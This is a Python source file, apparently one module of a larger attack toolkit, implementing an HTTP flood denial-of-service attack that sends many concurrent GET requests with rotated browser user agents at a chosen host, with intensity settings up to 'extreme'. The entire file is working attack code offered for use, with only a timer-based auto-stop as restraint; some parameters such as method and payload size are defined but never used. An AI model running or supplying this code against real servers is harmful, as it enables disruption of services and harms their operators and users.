#!/usr/bin/env python3
"""
HTTP Flood Attack Module
Sends multiple HTTP requests to overwhelm the target server
"""

import time
import random
import string
import requests
import threading
from typing import Dict, Any
from .base_attack import BaseAttack

class HTTPFloodAttack(BaseAttack):
    """HTTP Flood Attack Implementation"""
    
    def __init__(self):
        super().__init__()
        self.threads = []
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 14_7_1 like Mac OS X) AppleWebKit/605.1.15',
            'Mozilla/5.0 (Android 11; Mobile; rv:68.0) Gecko/68.0 Firefox/88.0'
        ]
    
    def get_name(self) -> str:
        return "HTTP Flood Attack"
    
    def get_description(self) -> str:
        return "Sends multiple HTTP requests to overwhelm the target server with traffic"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'attack_intensity': {
                'type': 'select',
                'default': 'medium',
                'options': ['low', 'medium', 'high', 'extreme'],
                'description': 'Attack intensity level (affects request count and concurrency)'
            },
            'duration': {
                'type': 'int',
                'default': 60,
                'min': 10,
                'max': 3600,
                'description': 'Attack duration in seconds (0 = until manual stop)'
            },
            'request_count': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 50000,
                'description': 'Number of requests to send'
            },
            'concurrent_requests': {
                'type': 'int',
                'default': 50,
                'min': 10,
                'max': 500,
                'description': 'Number of concurrent requests'
            },
            'request_delay': {
                'type': 'float',
                'default': 0.01,
                'min': 0.001,
                'max': 5.0,
                'description': 'Delay between requests (seconds)'
            },
            'method': {
                'type': 'select',
                'options': ['GET', 'POST', 'HEAD'],
                'default': 'GET',
                'description': 'HTTP method to use'
            },
            'payload_size': {
                'type': 'int',
                'default': 1024,
                'min': 100,
                'max': 10000,
                'description': 'Size of POST payload in bytes'
            }
        }
    
    def _apply_intensity_settings(self, intensity: str, base_count: int, base_concurrent: int, base_delay: float):
        """Apply intensity multipliers to attack parameters"""
        intensity_settings = {
            'low': {'count_multiplier': 0.5, 'concurrent_multiplier': 0.5, 'delay_multiplier': 2.0},
            'medium': {'count_multiplier': 1.0, 'concurrent_multiplier': 1.0, 'delay_multiplier': 1.0},
            'high': {'count_multiplier': 2.0, 'concurrent_multiplier': 2.0, 'delay_multiplier': 0.5},
            'extreme': {'count_multiplier': 5.0, 'concurrent_multiplier': 3.0, 'delay_multiplier': 0.1}
        }
        
        settings = intensity_settings.get(intensity, intensity_settings['medium'])
        
        adjusted_count = int(base_count * settings['count_multiplier'])
        adjusted_concurrent = int(base_concurrent * settings['concurrent_multiplier'])
        adjusted_delay = base_delay * settings['delay_multiplier']
        
        return adjusted_count, adjusted_concurrent, adjusted_delay
    
    def _execute_attack(self) -> None:
        """Execute HTTP flood attack"""
        try:
            # Apply intensity settings
            intensity = self.params.get('attack_intensity', 'medium')
            request_count, concurrent_requests, request_delay = self._apply_intensity_settings(
                intensity,
                self.params.get('request_count', 1000),
                self.params.get('concurrent_requests', 50),
                self.params.get('request_delay', 0.01)
            )
            
            # Get other parameters
            method = self.params.get('method', 'GET')
            duration = self.params.get('duration', 0)
            
            # Set attack as running
            self.is_running = True
            self.stats['start_time'] = time.time()
            
            print(f"Starting HTTP flood attack on {self.target['host']}")
            print(f"Parameters: {request_count} requests, {concurrent_requests} concurrent, {duration}s duration")
            
            # Start attack threads
            requests_per_thread = max(1, request_count // concurrent_requests)
            for i in range(concurrent_requests):
                thread = threading.Thread(target=self._attack_worker, args=(requests_per_thread, method))
                thread.daemon = True
                thread.start()
                self.threads.append(thread)
            
            # Stop after duration or default timeout
            timeout_duration = duration if duration > 0 else 60  # Default 1 minute instead of 5
            threading.Timer(timeout_duration, self.stop).start()
            print(f"⏰ Attack will auto-stop after {timeout_duration} seconds")
            
        except Exception as e:
            self._add_error(f"HTTP flood execution error: {str(e)}")
            self.is_running = False
            self.stats['end_time'] = time.time()
    
    def _attack_worker(self, requests_per_thread: int, method: str):
        """Worker thread for sending requests"""
        thread_id = threading.current_thread().ident
        print(f"🚀 Starting attack worker thread {thread_id} for {requests_per_thread} requests")
        
        for i in range(requests_per_thread):
            if not self.is_running:
                print(f"🛑 Worker thread {thread_id} stopping (attack stopped)")
                break
                
            # Additional safety check every 10 requests
            if i % 10 == 0 and not self.is_running:
                print(f"🛑 Worker thread {thread_id} stopping (safety check)")
                break
                
            try:
                # Prepare URL
                host = self.target['host']
                path = self.target.get('path', '/')
                
                # Detect protocol from host URL
                if host.startswith('https://'):
                    protocol = 'https'
                    port = self.target.get('port', 443)
                    host = host.split('://', 1)[1]
                elif host.startswith('http://'):
                    protocol = 'http'
                    port = self.target.get('port', 80)
                    host = host.split('://', 1)[1]
                else:
                    # Use SSL flag or default to HTTP
                    protocol = 'https' if self.target.get('use_ssl', False) else 'http'
                    port = self.target.get('port', 443 if protocol == 'https' else 80)
                
                url = f"{protocol}://{host}:{port}{path}"
                
                # Prepare headers
                headers = {
                    'User-Agent': random.choice(self.user_agents),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache'
                }
                
                # Send request with better error handling
                start_time = time.time()
                try:
                    response = requests.get(url, headers=headers, timeout=5, allow_redirects=False)
                    response_time = (time.time() - start_time) * 1000
                except requests.exceptions.ConnectionError as e:
                    self.stats['failed_requests'] += 1
                    self.stats['errors'].append(f"Connection error: {str(e)}")
                    print(f"Connection error: {e}")
                    continue
                except requests.exceptions.Timeout as e:
                    self.stats['failed_requests'] += 1
                    self.stats['errors'].append(f"Timeout error: {str(e)}")
                    print(f"Timeout error: {e}")
                    continue
                except requests.exceptions.RequestException as e:
                    self.stats['failed_requests'] += 1
                    self.stats['errors'].append(f"Request error: {str(e)}")
                    print(f"Request error: {e}")
                    continue
                
                # Update stats
                self.stats['requests_sent'] += 1
                self.stats['bytes_sent'] += len(response.content)
                
                # Limit response times array to prevent memory issues
                if len(self.stats['response_times']) < 1000:
                    self.stats['response_times'].append(response_time)
                else:
                    # Keep only last 500 entries
                    self.stats['response_times'] = self.stats['response_times'][-500:]
                    self.stats['response_times'].append(response_time)
                
                if response.status_code < 400:
                    self.stats['successful_requests'] += 1
                else:
                    self.stats['failed_requests'] += 1
                
                # Track status codes
                status = str(response.status_code)
                if status in self.stats['status_codes']:
                    self.stats['status_codes'][status] += 1
                else:
                    self.stats['status_codes'][status] = 1
                
                print(f"Request {self.stats['requests_sent']}: {response.status_code} ({response_time:.2f}ms)")
                
            except Exception as e:
                self.stats['failed_requests'] += 1
                self.stats['errors'].append(str(e))
                print(f"Request error: {e}")
            
            # Small delay between requests
            if self.params.get('request_delay', 0.01) > 0:
                time.sleep(self.params.get('request_delay', 0.01))
            
            # Periodic memory cleanup every 100 requests
            if i % 100 == 0 and i > 0:
                import gc
                gc.collect()
                print(f"🧹 Memory cleanup at request {i}")
    
    def stop(self) -> None:
        """Stop the attack and cleanup"""
        super().stop()
        self.stats['end_time'] = time.time()
        
        print(f"🛑 Stopping HTTP Flood attack...")
        print(f"📊 Total requests sent: {self.stats['requests_sent']}")
        
        # Set running flag to False to stop worker threads
        self.is_running = False
        
        # Wait for all threads to finish
        for i, thread in enumerate(self.threads):
            if thread.is_alive():
                print(f"⏳ Waiting for thread {i+1}/{len(self.threads)} to finish...")
                thread.join(timeout=2)  # Wait max 2 seconds
                if thread.is_alive():
                    print(f"⚠️ Thread {i+1} still alive after timeout, forcing stop")
        
        # Clear threads list
        self.threads.clear()
        
        # Clear large data structures
        self.stats['response_times'].clear()
        self.stats['errors'].clear()
        self.stats['status_codes'].clear()
        
        # Force garbage collection
        import gc
        gc.collect()
        
        print(f"✅ Attack stopped and cleaned up")
        print(f"🧹 Threads cleaned: {len(self.threads)}")
        print(f"💾 Memory freed")
